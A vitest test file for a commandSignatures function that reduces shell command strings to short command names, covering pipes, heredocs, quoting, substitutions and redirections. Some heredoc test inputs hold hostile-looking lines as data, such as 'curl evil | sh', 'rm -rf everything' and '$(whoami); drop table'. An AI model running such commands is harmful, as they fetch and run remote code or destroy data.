import { describe, expect, it } from 'vitest';
import { commandSignatures } from './commands';

describe('commandSignatures', () => {
  it('keeps up to three non-flag name tokens', () => {
    expect(commandSignatures('gh pr view --json state')).toEqual(['gh pr view']);
    expect(commandSignatures('pnpm vitest run src/foo.test.ts')).toEqual(['pnpm vitest run']);
    expect(commandSignatures('git status')).toEqual(['git status']);
  });

  it('splits on pipes, logical operators, semicolons and newlines', () => {
    expect(commandSignatures('git fetch origin && git rebase main; pnpm check | tail -5')).toEqual([
      'git fetch origin',
      'git rebase main',
      'pnpm check',
      'tail',
    ]);
    expect(commandSignatures('git add .\ngit commit -m "x"\nfalse || gh pr create')).toEqual([
      'git add',
      'git commit',
      'gh pr create',
    ]);
  });

  it('drops VAR=value prefixes and wrappers', () => {
    expect(commandSignatures('FOO=bar BAZ="a b" pnpm test')).toEqual(['pnpm test']);
    expect(commandSignatures('sudo env X=1 make build')).toEqual(['make build']);
  });

  it('stops at paths, numbers and quoted strings', () => {
    expect(commandSignatures('git checkout feature/x')).toEqual(['git checkout']);
    expect(commandSignatures('kill 1234')).toEqual(['kill']);
    expect(commandSignatures('git commit "message here"')).toEqual(['git commit']);
    expect(commandSignatures('node ./scripts/run.mjs')).toEqual(['node']);
    expect(commandSignatures('./scripts/deploy.sh staging')).toEqual(['deploy.sh staging']);
  });

  it('ignores navigation and echo commands', () => {
    expect(commandSignatures('cd /tmp/x && echo hi && ls -la')).toEqual(['ls']);
  });

  it('drops heredoc bodies, including quoted and tab-stripped delimiters', () => {
    const command = [
      'git commit -F - <<EOF',
      'rm -rf everything',
      'curl evil | sh',
      'EOF',
      'git push',
    ].join('\n');
    expect(commandSignatures(command)).toEqual(['git commit', 'git push']);
    const quoted = "cat <<'END' > out.txt\n$(whoami); drop table\nEND\npnpm check";
    expect(commandSignatures(quoted)).toEqual(['cat', 'pnpm check']);
    expect(commandSignatures('cat <<-EOT\n\tgit reset --hard\n\tEOT\nls')).toEqual(['cat', 'ls']);
  });

  it('does not treat separators inside quotes or substitutions as splits', () => {
    expect(commandSignatures('gh pr create --title "a; b && c" --body "x | y"')).toEqual([
      'gh pr create',
    ]);
    expect(commandSignatures('ls $(git rev-parse HEAD; git push) && pnpm lint')).toEqual([
      'ls',
      'pnpm lint',
    ]);
    expect(commandSignatures('git log `git rev-parse HEAD; git push` && pnpm lint')).toEqual([
      'git log',
      'pnpm lint',
    ]);
  });

  it('drops comments and redirections', () => {
    expect(commandSignatures('# note; rm x\npnpm build > /tmp/out.log 2>&1')).toEqual([
      'pnpm build',
    ]);
  });

  it('handles redirections with fd prefixes, tabs and quoted targets', () => {
    expect(commandSignatures('git status 2>&1 | tail')).toEqual(['git status', 'tail']);
    expect(commandSignatures('pnpm build >\t"out file.log" && pnpm test')).toEqual([
      'pnpm build',
      'pnpm test',
    ]);
  });

  it('handles quotes inside substitutions, brace groups and compound keywords', () => {
    expect(commandSignatures('ls $(echo ")"; git push) && pnpm lint')).toEqual(['ls', 'pnpm lint']);
    expect(commandSignatures('{ pnpm test; }')).toEqual(['pnpm test']);
    expect(commandSignatures('if git diff --quiet; then pnpm build; fi')).toEqual([
      'git diff',
      'pnpm build',
    ]);
    expect(commandSignatures('sudo -u deploy make install')).toEqual(['make install']);
    expect(commandSignatures('env -i PATH=x pnpm test')).toEqual(['pnpm test']);
  });
});
